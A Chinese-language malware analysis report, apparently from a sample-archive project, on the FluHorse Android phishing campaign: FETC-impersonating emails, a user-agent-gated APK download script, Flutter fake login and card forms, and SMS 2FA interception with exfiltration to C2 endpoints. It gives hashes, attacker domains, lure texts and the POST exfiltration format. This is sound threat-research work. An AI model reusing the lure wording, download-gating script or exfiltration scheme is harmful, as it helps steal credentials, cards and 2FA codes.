# [事件] FluHorse采用Flutter跨平台高仿百万下载量东亚应用登录界面窃取账密与2FA

* **攻击类型**：密码框诱导 / 跨平台自绘高仿界面钓鱼木马与 2FA 短信劫持（Android Flutter 克隆应用、WebView 钓鱼外框、凭据与银行卡窃取、入站短信静默转发）
* **活跃时间与地区**：最早可追溯至 2022 年 5 月（Check Point Research 于 2023 年 5 月 4 日披露，本地样本首次发现于 2023-05-14） · 中国台湾、越南及更广泛东亚地区（含中文、日语及越南语用户群） · 受仿冒的台湾远通电收 `ETC` 官方应用在 Google Play 拥有超 1,000,000 次安装（官方称用户超 600 万、日交易约 1,600 万笔）；攻击邮件波及政府部门及大型工业企业高价值雇员；部分基于 Flutter 构建的恶意样本在上传 VirusTotal 后长达 3 个月检出率仍为 `0 / 65`（披露共 13 个样本哈希与 9 个域名）。
* **涉事软件与样本**：
  * **伪装应用与目标行业**：台湾远通电收电子收费 `ETC`（Far Eastern Electronic Toll Collection Co., Ltd / FETC）、某大型东亚交通应用、某大型银行应用、配送类应用，以及面向中文/东亚用户的交友诱饵应用 `Night Love` / `夜の恋`（未对应特定正版原型，以应用内嵌钓鱼浏览器形式运营）
  * **涉诈与仿冒域名**：邮件发件地址 `fetc.net.tw-notice@twfetc.com`；仿冒官网及钓鱼下载页 `https://www.fetc-net[.]com`（高仿正版 `fetc.net.tw`）；C2 与钓鱼域名 `info1.yelove.xyz`、`jp.yelove.xyz`、`h5.yelove.xyz`、`api.vpbankem.com`、`api.fetctw.xyz`、`api.fetc-net.com`、`api.usadmin-3.top`、`www.pcdstl.com`、`h5.spusp.xyz`
  * **本地实测样本（`夜の恋` 交友诱饵变体）**：包名 `com.dsfdgfd.sdfsdf`，显示名 `夜の恋`，自签名证书 `CN=1, OU=2, O=3, L=4, ST=5, C=6`（签发日期 `2023-02-01`），SHA-256 `0a577ee60ca676e49add6f266a1ee8ba5434290fa8954cc35f87546046008388`（样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/raw_archives/FluHorse_0a577ee60ca6_0a577ee60ca676e49add6f266a1ee8ba5434290fa8954cc35f87546046008388.zip` 及 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/FluHorse_0a577ee60ca676e4.apk`）
  * **其余公开样本 SHA-256（Check Point Research 披露）**：
    * 交通收费类（Toll app）：`2811f0426f23a7a3b6a8d8bb7e1bcd79e495026f4dcdc1c2fd218097c98de684`、`416e22d6b85d6633d1da000058efb3cd597b8b7df5d77a6c3456464d65a775b3`、`910707dd041c13f3379115bdf93bb4984ac20b9ecafd59f93e5089ab3a141e67`、`659f69d660179d0e8a5f4c2850c51a05529e0ef06ac739ca6f61fe470917ee96`
    * 银行类（Major banking app）：`2e18c919ad53a66622e404a96cbde15f237a7bfafed1c0896b6b7e289bc230d6`（VirusTotal `0/65` 样本 `app-release.apk`，18.24 MB）、`8b591b5488dab8adb485ea55197148d6b39715da562537c7d8b1a79cd3639510`、`9220752302e2bca0002ea701c772b2f2306831711b1c323157ef2573f176821a`、`d78fa2c475ea08f90ef6b189d2a3fddc9ead86ae43df272e9083f92f7a47aabe`、`de86b0fbbd343f3fc5bb6c19a067a6f063b423132e19c6004c7b696ea1fe0c7d`
    * 交友与交通/配送类：`74008170fc5de4d40bcc97b8e2c6fbdb01889805c6ca456fd08134881cad0d2c`（Dating app）、`d8a777b050ba27eeb41c0035f3477882d7eafc56edfcbe1e8cef05a7e85c8b9e`（Delivery）、`e54a2581545477882a1b7c1f9cbb74fb2aa97fcf1ee8b097c8085302ed6fbf36`（Major transportation app）
  * **恶意家族与关键权限**：`FluHorse`；恶意功能完全由 Google Flutter（Dart AOT）实现；无障碍服务与悬浮窗均未作为核心依赖，主要索取短信与网络权限（`READ_SMS`、`RECEIVE_SMS`、`READ_PHONE_STATE`、`INTERNET`、`ACCESS_NETWORK_STATE`、`ACCESS_WIFI_STATE`、`WAKE_LOCK`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：高信誉机构钓鱼邮件投递与 UA 过滤侧载

* **行为序列与强迫交互**：
  1. **冒充知名机构群发催缴钓鱼邮件**：攻击者主要通过电子邮件定向投递诱饵，收件人涵盖东亚地区政府部门雇员及大型工业企业人员。在台湾地区的 ETC 攻击链中，攻击者使用发件地址 `fetc.net.tw-notice@twfetc.com` 冒充台湾远通电收（FETC），声称受害者有一笔即将到期的通行费，并附带仿冒域名 `https://www.fetc-net[.]com`（近似正版 `fetc.net.tw`）及假冒客服电话。
  2. **客户端 User-Agent 检测与定向下发 APK**：受害者点击邮件链接打开钓鱼网站后，页面中的客户端 JavaScript 脚本会检查浏览器 `navigator.userAgent`。若识别为 `iphone os` 或 `ipad`，仅在控制台记录日志而不下发载荷；仅当识别为 `midp`、`ucweb`、`android`、`windows ce` 或 `windows mobile` 时，才自动跳转至 `fetc.apk` 触发安装包下载，借此过滤桌面安全分析人员与 iOS 设备并引导 Android 用户侧载安装。
* **真实诱骗原话 / 界面文案**：

> **【钓鱼邮件正文（Check Point 报告译文及原址信息）】**
> * `"Dear eTag user: Your one-time toll of 128 yuan expires on January 10, 2023. To avoid a fine of 300 yuan per transaction, please use your mobile phone to click and download the Yuantong Electric Collection App as soon as possible. Pay online. https://www.fetc-net[.]com"`（亲爱的 eTag 用户：您有一笔 128 元的一次性通行费将于 2023 年 1 月 10 日到期。为避免每笔 300 元的罚款，请尽快使用手机点击并下载远通电收 App 在线缴费。）
> * 邮件落款与客服信息：`"Far Eastern Electronic Toll Collection Co,Ltd.All Right Reserved. Yuantong Electric has trademarks and copyrights, please do not copy or reprint without authorization. If you have any questions, please call Yuantong Customer Service Line 02-77161998. Thanks."`

#### 阶段 2：安装启动与低摩擦短信权限索取

* **行为序列与强迫交互**：
  1. **利用 Flutter 自绘框架实现长期免杀**：应用基于 Google Flutter（部分样本辅以少量 Kotlin 代码）开发，核心恶意逻辑编译进 Dart AOT 原生动态库，且不添加额外复杂检查或反分析花招，凭 Flutter 自定义虚拟机及极简功能面在 VirusTotal 上传长达 3 个月后仍维持 `0 / 65` 检出率。
  2. **仅索取短信等常规通信权限**：安装启动后，恶意应用不索取易触发高危告警的无障碍服务（`AccessibilityService`）或设备管理器（`DeviceAdmin`），而是直接弹出系统标准权限请求框，要求授予读取和接收短信的权限，为后续在后台拦截 2FA 验证码做准备。
* **真实诱骗原话 / 界面文案**：

> **【系统权限弹窗（本地样本 `夜の恋` 实机截图提取）】**
> * `"Allow 夜の恋 to send and view SMS messages?"`（允许「夜の恋」发送和查看短信吗？）

![阶段 2 实景（报告原图）：FluHorse 银行类恶意样本 app-release.apk（SHA-256 2e18c919...）上传 VirusTotal 三个月后检出率仍为 0/65](../../assets/report_screenshots/p2_cred/research-checkpoint-com-d5b1193b4b_a0df1ad3.png)

![阶段 2 实景（本机实拍）：FluHorse 本地样本 夜の恋（0a577ee60ca6...）启动后加载 https://jp.yelove.xyz/home/online 并弹出短信权限请求 Allow 夜の恋 to send and view SMS messages?](../../assets/samples/android/0a577ee60ca6_emu_step1.png)

#### 阶段 3：高仿 Flutter 登录表单与钓鱼网页框窃取账密和银行卡

* **行为序列与强迫交互**：
  1. **ETC / 银行类变体（原生 Flutter 三屏高仿采集）**：恶意应用内部仅包含 3 个自绘界面。第 1 屏像素级复刻正版应用首页外观（但正版 ETC 首页并无登录输入框，而是独立页面登录；恶意版直接在入口窗体放置账号与密码输入框）诱骗受害者提交登录凭据；第 2 屏随即弹出信用卡信息采集表单，要求输入卡号、有效期和 CVC 安全码。所填敏感信息通过 HTTPS POST 分别回传至 C2 的 `/addcontent` 与 `/addcontent2` 端点。
  2. **交友类变体（`Night Love` / `夜の恋`，内嵌钓鱼网页浏览器壳）**：此类变体未模仿特定已知应用，应用自身无独立原生多屏业务，而是充当内嵌浏览器窗口，直接加载攻击者控制的钓鱼网站（如 `https://jp.yelove.xyz/home/online`），诱导受害者在网页中填写信用卡卡号、持卡人姓名、有效期与 CVV 并以 JSON 格式提交至 `/addcontent2` 端点。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（ETC 变体前两屏交互流程）】**
> * 第一屏提示用户输入账号登录凭据，第二屏要求用户填写信用卡详情，界面视觉与正版 ETC 入口高度一致。

#### 阶段 4：“系统繁忙”拖延窗口与 2FA 短信静默拦截盗刷

* **行为序列与强迫交互**：
  1. **展示“系统繁忙”等待页麻痹受害者**：受害者提交账密和信用卡信息后，应用跳转至第 3 屏，谎称系统繁忙或正在处理数据，要求受害者等待约 10 分钟（several minutes），诱使受害者切出应用或耐心等待而不立即挂失止损。
  2. **实时监听入站短信转发 2FA 验证码**：在受害者等待期间，攻击者利用窃取的账密和银行卡信息发起真实登录或盗刷交易；当银行或服务商下发双因素认证（2FA）短信时，恶意应用内的短信监听组件截获全部入站短信内容，立即通过 HTTPS POST 请求（路径 `/addcontent3`，表单字段 `ids=&c4=<短信正文>`）外传至 C2 服务器，使攻击者顺利完成资金盗刷或账户接管。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（第 3 屏拖延界面文案）】**
> * `"the data is being processed"` / `"system is busy"`（提示数据正在处理中或“系统繁忙”，要求受害者等待 10 分钟 / 数分钟）

![阶段 4 实景（报告原图）：FluHorse 凭据窃取、拖延等待与后台 2FA 短信实时拦截攻击全流程示意图](../../assets/report_screenshots/p2_cred/research-checkpoint-com-d5b1193b4b_c8c7f09a.png)

---

### 真实样本静态逆向与代码对抗特征

* **客户端 UA 过滤下载脚本（钓鱼落地页 JavaScript）**：
  钓鱼网站通过 `navigator.userAgent` 过滤非移动终端，仅对 Android 等移动 UA 触发 `fetc.apk` 下载：
  ```javascript
  var user = navigator.userAgent;
  if (user.match(/(iphone os)/i)) {
      console.log("isphone");
  } else if (user.match(/ipad/i)) {
      console.log("isipad");
  } else if (user.match(/(midp|ucweb|android|windows ce|windows mobile)/i)) {
      window.location.href = "fetc.apk";
  };
  ```
* **Flutter AOT 逆向难点与 Dart 对象池定位**：
  * 恶意业务逻辑全部位于 Flutter 编译生成的 Dart AOT 原生库（如本地样本 `lib/arm64-v8a/libapp.so`，大小 3,523,480 字节，配合 `libflutter.so`）中，DEX 层无任何 C2 通信逻辑，仅保留基础入口 `MainActivity` 及短信插件接收器 `com.shounakmulay.telephony.sms.IncomingSmsReceiver`。
  * ARM64 下 Flutter 运行时使用 `R15` 作为自定义栈指针而非标准 `SP`，并使用寄存器 `X27` 传递 Dart 对象池（Object Pool）指针；IDA 直接静态反编译无法找到 C2 字符串的交叉引用，Check Point 团队结合 `reFlutter`、`Frida` 内存转储与改进后的 `flutter-re-demo` 脚本（将 `DartUnkObjNNN` 结构末尾 `unk` 字段转为 `OFFSET QWORD` 并补充 `X27` 偏移解析模式）才还原出关键函数 `sub_70FD611C0C`（短信外传）、`sub_70FD61EBC4`（账密外传）及 `sub_70FD61EECC`（银行卡外传）。
* **本地样本 `libapp.so` 提取出的源码结构与权限配置**：
  * 核心 Dart 模块路径：`package:sms_flutter/main.dart`（主入口与 `package:permission_handler` 权限申请）、`package:sms_flutter/api/login.dart`（数据外传逻辑）、`package:sms_flutter/views/webifrview.dart`（内嵌钓鱼网页视图，直接加载 `https://jp.yelove.xyz/home/online` 及 `https://info1.yelove.xyz/`）。
  * 本地样本极简 7 项核心权限：`READ_SMS`、`RECEIVE_SMS`、`READ_PHONE_STATE`、`INTERNET`、`ACCESS_NETWORK_STATE`、`ACCESS_WIFI_STATE`、`WAKE_LOCK`（无 `AccessibilityService`、无 `DeviceAdmin`）。
* **C2 外传协议规范（单向 HTTPS POST，无服务端下发指令）**：
  * `/addcontent`（POST）：窃取账密，字段 `c1`（用户名）、`c2`（密码）。
  * `/addcontent2`（POST）：窃取信用卡数据，APK 端字段 `ids`（空）、`c3`（卡号）、`c33`（有效期）、`c333`（CVC）；Web 约会版改为 JSON 请求体：
    ```json
    POST https://jp.yelove.xyz/addcontent2
    {"cardNumber":"1234253456345","name":"sfsdfgfde dg sdg","expiryDate":"11/27","cvvCode":"150"}
    ```
  * `/addcontent3`（POST）：转发截获的短信，请求头 `user-agent: Dart/2.16 (dart:io)`、`content-type: application/x-www-form-urlencoded; charset=utf-8`，请求体 `ids=&c4=<SMS正文>`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Check Point Research: Eastern Asian Android Assault - FluHorse](https://research.checkpoint.com/2023/eastern-asian-android-assault-fluhorse)
* **真实下载样本**：
  * [MalwareBazaar 样本归档 (`0a577ee60ca676e49add6f266a1ee8ba5434290fa8954cc35f87546046008388`)](https://bazaar.abuse.ch/sample/0a577ee60ca676e49add6f266a1ee8ba5434290fa8954cc35f87546046008388/) | 本地路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/raw_archives/FluHorse_0a577ee60ca6_0a577ee60ca676e49add6f266a1ee8ba5434290fa8954cc35f87546046008388.zip`；解包 APK：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/FluHorse_0a577ee60ca676e4.apk`
